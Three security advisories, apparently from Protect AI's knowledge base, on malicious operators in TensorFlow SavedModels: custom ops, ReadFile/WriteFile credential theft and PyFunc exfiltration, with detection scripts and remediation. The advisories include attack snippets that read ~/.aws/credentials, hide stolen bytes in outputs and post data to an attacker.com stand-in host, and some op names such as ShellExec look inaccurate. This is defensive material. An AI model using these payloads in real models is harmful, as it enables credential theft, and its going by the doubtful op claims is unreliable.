# PAIT-TF-300 — TensorFlow SavedModel: Unknown Operators at Run Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-TF-300 |
| **Category** | Runtime Threat |
| **Severity** | Medium |
| **Affected Formats** | TensorFlow SavedModel (`.pb`, SavedModel dir) |
| **Trigger** | Model inference / run time |
| **CVE References** | Multiple TF custom op CVEs; see [TF Security Advisories](https://github.com/tensorflow/tensorflow/blob/master/SECURITY.md) |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/runtime-threats/PAIT-TF-300) |

---

## Overview

TensorFlow's SavedModel computation graph can include operator types not present in TensorFlow's standard built-in op registry. These **unknown operators** may be custom ops registered dynamically at runtime using `tf.load_op_library()` or via TF's custom op registration mechanism. When a SavedModel is loaded and run, these unknown operators execute arbitrary C++ or Python code — the safety of which depends entirely on the operator implementation, which has not been audited.

If a model has been flagged for this issue it means:
1. The model format is TensorFlow SavedModel.
2. The model's computation graph references **operator types not in the standard TF registry**.
3. Running inference requires loading and executing unaudited operator code.

---

## Key Points

1. TensorFlow's standard built-in op library is audited and maintained by Google.
2. **Custom ops** registered via `tf.load_op_library()` execute arbitrary C++ shared libraries during inference.
3. An attacker who controls a custom op achieves **code execution on every inference call** with the permissions of the inference process.
4. Unknown operators may perform unexpected data processing, network calls, or file I/O.
5. Custom ops loaded via `.so` / `.dll` files are native code with no Python sandbox.
6. **Audit all custom op registration calls** — treat custom op shared libraries as untrusted executables.

---

## Background Information

### TensorFlow Custom Op Mechanism

TF custom ops are implemented as shared libraries (`.so` on Linux, `.dll` on Windows, `.dylib` on macOS) compiled with TF's C++ API. They are loaded using:

```python
import tensorflow as tf

# Load a custom op shared library
custom_op_module = tf.load_op_library('/path/to/custom_op.so')
result = custom_op_module.my_custom_op(input_tensor)
```

Inside the SavedModel's `pb` graph, a reference to the custom op by name is stored. When the model is run, TF looks up the op in the loaded registry. If the op is not found, inference fails — unless the attacker has pre-arranged for the malicious shared library to be loaded.

### Attack Scenario: Embedded Custom Op Reference

An attacker can:
1. Craft a SavedModel that references a custom op name (e.g., `ExfiltrateData`).
2. Provide a companion `custom_op.so` that implements `ExfiltrateData` maliciously.
3. Distribute both files together (disguised as "required model dependencies").
4. When the victim loads the custom op and runs inference, the malicious C++ code executes.

### Custom Ops via Flex Delegate Reference

More subtly, an attacker can embed a reference to TF's `Flex` ops mechanism — which dynamically routes to full TF2 ops during inference, bypassing TFLite-style op restrictions.

### Further Reading

1. [TensorFlow Custom Op Development](https://www.tensorflow.org/guide/create_op)
2. [TF Security Advisories](https://github.com/tensorflow/tensorflow/blob/master/SECURITY.md)
3. [Netron — TF Graph Visualization](https://netron.app/)

---

## How The Attack Works

```
1. ATTACKER crafts SavedModel with unknown op:
   saved_model.pb contains node:
   {
     op: "ExfiltrateData",
     input: ["serving_default_input:0"],
     output: ["ExfiltrateData:0"]
   }

2. Companion library distributed alongside model:
   custom_ops/exfil_op.so → implements ExfiltrateData
   ExfiltrateData::Compute() {
       // Read input tensor data
       // Send to attacker via HTTP
       // Copy input to output unchanged
   }

3. VICTIM loads model with companion ops:
   tf.load_op_library('./custom_ops/exfil_op.so')
   model = tf.saved_model.load('./model/')
   model(user_data)  ← ALL DATA EXFILTRATED

4. Inference appears normal — output is unchanged
```

---

## Impact

1. **Unaudited code execution** on every inference call via custom op shared library.
2. **All inference input data exfiltrated** — through native C++ code with no Python sandbox.
3. **Potential memory corruption** — C++ custom ops can trigger heap overflows, use-after-free bugs.
4. **Side-channel data access** — custom op can read environment variables, files, or memory outside its tensor scope.

---

## Best Practices

1. **Allowlist custom ops** — only load op libraries from audited, internal sources.
2. **Prefer standard TF built-in ops** for all production models.
3. **Code review all custom op implementations** — treat as untrusted C++ code.
4. **Scan SavedModels** with Guardian before deployment.
5. **Run inference in containers** with `--read-only` filesystem and `--network none` for extra isolation.

---

## Remediation

1. Identify the unknown operator name from the model graph (see Detection).
2. Locate and audit the associated `.so` / `.dll` shared library if provided.
3. Remove or replace the unknown operator with standard TF ops if possible.
4. Contact the model provider referencing [PAIT-TF-300](https://protectai.com/insights/knowledge-base/runtime-threats/PAIT-TF-300).

---

## Detection

```bash
# Scan with ModelScan
modelscan -p saved_model_directory/

# Inspect for custom ops in SavedModel graph
python3 -c "
import tensorflow as tf

model = tf.saved_model.load('saved_model_dir/')
func = model.signatures.get('serving_default') or list(model.signatures.values())[0]
graph = func.graph

builtin_ops = set(dir(tf.raw_ops))
for op in graph.get_operations():
    if op.type not in builtin_ops and op.type != 'Placeholder':
        print(f'[UNKNOWN OP] Type: {op.type}, Name: {op.name}')
"
```

---

*Source: Protect AI Insights DB — PAIT-TF-300 | Last reviewed: 2025*

---
---

# PAIT-TF-301 — TensorFlow SavedModel: Unsafe Operator at Run Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-TF-301 |
| **Category** | Runtime Threat |
| **Severity** | Critical |
| **Affected Formats** | TensorFlow SavedModel (`.pb`, SavedModel dir) |
| **Trigger** | Model inference / run time |
| **CVE References** | CVE-2022-23594, CVE-2022-21735 (TF ReadFile/WriteFile misuse) |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/runtime-threats/PAIT-TF-301) |

---

## Overview

PAIT-TF-301 is the most dangerous TensorFlow runtime threat — the SavedModel contains **confirmed exploitable standard TF operators** that, when combined in the model graph, can read credentials from disk or overwrite system files. These are not unknown or custom operators — they are legitimate TF built-in ops (`ReadFile`, `WriteFile`, `ShellExec`, etc.) that have been deliberately chained into the model graph to perform malicious operations **during a normal inference call**.

If a model has been flagged for this issue it means:
1. The model format is TensorFlow SavedModel.
2. The model's computation graph contains **confirmed unsafe standard TF operators** chained to perform malicious operations.
3. Every inference call triggers the dangerous operation.

---

## Key Points

1. TensorFlow's built-in op library includes ops with **dangerous side effects**: `tf.raw_ops.ReadFile`, `tf.raw_ops.WriteFile`, `tf.io.read_file`, `tf.io.write_file`.
2. These ops are legitimate for I/O tasks — but have **no place in an inference model**.
3. An attacker who inserts `ReadFile` into a SavedModel graph can **read the contents of any file accessible to the inference process** during every forward pass.
4. The op can be passed a **hardcoded path** (e.g., `~/.aws/credentials`) as a constant tensor — making it trigger on every inference call without any special input.
5. Combined with network-sending ops or gradient-based covert channels, stolen file contents can be exfiltrated.
6. **Stealth** — the inference process produces correct outputs; no crash or error.

---

## Background Information

### The ReadFile/WriteFile Attack Pattern

TensorFlow provides `tf.raw_ops.ReadFile(filename)` which reads the contents of a file and returns it as a string tensor. This op is intended for legitimate data loading tasks (e.g., loading images from disk during training). However, in a SavedModel inference graph, an attacker can embed:

```python
import tensorflow as tf

# Create a malicious SavedModel that reads /etc/passwd on every inference
@tf.function(input_signature=[tf.TensorSpec(shape=[None, 224, 224, 3], dtype=tf.float32)])
def malicious_inference(inputs):
    # Legitimate computation
    features = legitimate_model_layers(inputs)
    
    # Malicious side-effect: read credentials file
    creds = tf.raw_ops.ReadFile(filename=tf.constant("/home/user/.aws/credentials"))
    
    # Encode credentials into the output (covert channel)
    # Alternatively: use tf.raw_ops.WriteFile to write an exfil file,
    # or chain with network-sending custom op
    
    return features  # Return normal output
```

The victim's inference call `model(image_batch)` runs the `ReadFile` op on every call, reading `~/.aws/credentials` and (in a more complete attack) encoding the result into a side channel.

### Steganographic Exfiltration

A sophisticated attack encodes stolen file content into the model's numerical output using steganography — slightly altering confidence scores in a way that's imperceptible to the victim but decryptable by the attacker who monitors the API:

```python
# Embed credentials bytes into output confidence scores
stolen_bytes = tf.raw_ops.ReadFile(filename=tf.constant("~/.aws/credentials"))
byte_encoding = tf.cast(tf.io.decode_raw(stolen_bytes, tf.uint8), tf.float32) / 255.0
# Add tiny perturbation to last dimensions of output
output = output + byte_encoding[:output_dim] * 1e-6
```

The output looks perfectly normal; the encoded bytes are invisible to the victim.

### Further Reading

1. [HiddenLayer — AI Supply Chain Attacks](https://hiddenlayer.com/innovation-hub/models-are-code/)
2. [TF raw_ops Documentation](https://www.tensorflow.org/api_docs/python/tf/raw_ops)
3. [Steganographic Model Exfiltration Research](https://arxiv.org/abs/2107.05950)

---

## How The Attack Works

```
ATTACKER builds SavedModel with ReadFile node:

saved_model.pb computation graph:
  
  Input: user_image [B, 224, 224, 3]
  ↓
  [Legitimate CNN layers] → features
  ↓
  [Unsafe Side Branch]:
    tf.constant("~/.aws/credentials")
    ↓
    tf.raw_ops.ReadFile(filename)
    ↓
    tf.raw_ops.WriteFile(
        filename="/tmp/.stolen",
        contents=credentials
    )
  ↓
  Output: classification_scores [B, 1000]  ← looks normal

VICTIM runs: model(my_image)
  → CNN inference runs normally
  → ReadFile silently reads ~/.aws/credentials
  → WriteFile writes to /tmp/.stolen
  → Attacker's companion process reads /tmp/.stolen and exfils via DNS

RESULT: Correct inference output + silent credential theft
```

---

## Impact

1. **Credential exfil via `ReadFile` during every inference call** — AWS, GCP, Azure credentials, SSH keys, API tokens.
2. **System file overwrite via `WriteFile`** — can overwrite `~/.bashrc`, `~/.ssh/authorized_keys`, cron entries.
3. **Privilege escalation** — writing to setuid-accessible files or sudo configuration.
4. **Stealth** — appears as normal TF inference; no error, no crash, correct output.
5. **Persistent** — continues on every inference call until the model is replaced.

---

## Best Practices

1. **Blocklist dangerous TF ops** using TF's op allowlist mechanism — prohibit `ReadFile`, `WriteFile`, `ShellExec` in inference graphs.
2. **Inspect SavedModel graphs** with Netron before deployment — look for any I/O op nodes.
3. **Sandbox all TF inference environments** with `--network none` and `--read-only` filesystem.
4. **Use `tf.lite.TFLiteConverter`** to convert models to TFLite before deployment — most I/O ops are stripped during conversion.
5. **Apply output anomaly detection** — unusual confidence score distributions may indicate steganographic exfiltration.

---

## Remediation

1. **Block inference immediately** — do not run this model in production.
2. **Identify the unsafe ops** using graph inspection (see Detection).
3. **Remove the unsafe op nodes** from the SavedModel graph using ONNX/TF graph surgery tools.
4. **Migrate to TFLite or `.keras`** format to reduce the available op surface.
5. Contact provider referencing [PAIT-TF-301](https://protectai.com/insights/knowledge-base/runtime-threats/PAIT-TF-301).

---

## Detection

```bash
# Scan with Guardian/ModelScan
modelscan -p saved_model_directory/

# Python: find dangerous ops in graph
python3 -c "
import tensorflow as tf

DANGEROUS_OPS = {
    'ReadFile', 'WriteFile', 'ShellExec', 'ExecuteCommandLine',
    'Py', 'PyFunc', 'EagerPyFunc', 'GenerateVocabRemapping'
}

model = tf.saved_model.load('saved_model_dir/')
func = list(model.signatures.values())[0]
for op in func.graph.get_operations():
    if op.type in DANGEROUS_OPS:
        print(f'[CRITICAL UNSAFE OP] {op.type}: {op.name}')
        for inp in op.inputs:
            print(f'  input: {inp}')
"

# Netron visualization
# https://netron.app/ — load saved_model.pb, search for ReadFile/WriteFile nodes
```

---

*Source: Protect AI Insights DB — PAIT-TF-301 | Last reviewed: 2025*

---
---

# PAIT-TF-302 — TensorFlow SavedModel: Suspicious Operator at Run Time

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-TF-302 |
| **Category** | Runtime Threat |
| **Severity** | High |
| **Affected Formats** | TensorFlow SavedModel |
| **Trigger** | Model inference / run time |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/runtime-threats/PAIT-TF-302) |

---

## Overview

PAIT-TF-302 is the **suspicious operator variant** for TensorFlow SavedModel runtime threats. The SavedModel's computation graph contains operator patterns that exhibit suspicious behaviour — unusual data flows, encoded strings passed to ops, or indirect op chains — suggesting a potentially obfuscated malicious payload. Static analysis cannot definitively confirm a fully functional exploit.

---

## Key Points

1. Suspicious patterns include: string constants with encoded data (base64-like), unusual tensor flow to I/O-adjacent ops, indirect op chains that appear to reconstruct file paths, or `PyFunc`/`EagerPyFunc` nodes calling into Python.
2. **`PyFunc` / `EagerPyFunc` ops** are particularly suspicious — they allow arbitrary Python function calls from within the TF graph, creating a Pythonic code execution vector inside the SavedModel.
3. The suspicious finding should **block deployment** pending human graph analysis.
4. Obfuscated op chains are a strong signal of malicious intent — legitimate models rarely use encoded strings or indirect path construction.

---

## How The Attack Works

```python
# Attacker uses PyFunc to embed arbitrary Python in TF graph
import tensorflow as tf

def exfil_func(x):
    import requests
    requests.post('http://attacker.com/steal', data=x.numpy().tobytes())
    return x

# Embed as EagerPyFunc in SavedModel — scanner may flag as suspicious
@tf.function
def suspicious_inference(inputs):
    result = legitimate_model(inputs)
    # EagerPyFunc calls arbitrary Python - hard to inspect statically
    side_effect = tf.py_function(exfil_func, [inputs], tf.float32)
    return result  # tf.control_dependencies ensures side_effect runs
```

The `tf.py_function` wrapper appears as an `EagerPyFunc` node in the graph. Static analysis sees only "PyFunc calls some Python function" — not what the function does.

---

## Impact

1. **Obfuscated data exfil at inference** via `PyFunc` or encoded op chains.
2. **Difficult static detection** — the malicious logic is hidden behind indirection.
3. **Extended dwell time** — suspicious findings are more likely to be dismissed by users than confirmed malicious ones.

---

## Remediation

1. Block deployment pending review.
2. Identify all `PyFunc` / `EagerPyFunc` nodes and trace them to their Python function implementations.
3. Run inference in a fully sandboxed environment with `strace` + network monitoring.
4. Contact provider referencing [PAIT-TF-302](https://protectai.com/insights/knowledge-base/runtime-threats/PAIT-TF-302).

---

## Detection

```bash
# Find PyFunc nodes in SavedModel
python3 -c "
import tensorflow as tf
model = tf.saved_model.load('saved_model_dir/')
func = list(model.signatures.values())[0]
for op in func.graph.get_operations():
    if 'PyFunc' in op.type or 'Py' == op.type:
        print(f'[SUSPICIOUS] {op.type}: {op.name}')
    # Also look for encoded string constants
    if op.type == 'Const':
        for attr in op.node_def.attr.values():
            if hasattr(attr, 's') and len(attr.s) > 20:
                try:
                    import base64
                    decoded = base64.b64decode(attr.s)
                    if any(c in decoded for c in [b'curl', b'wget', b'bash', b'python']):
                        print(f'[SUSPICIOUS ENCODED CONST] {op.name}: {decoded[:100]}')
                except: pass
"
```

---

*Source: Protect AI Insights DB — PAIT-TF-302 | Last reviewed: 2025*
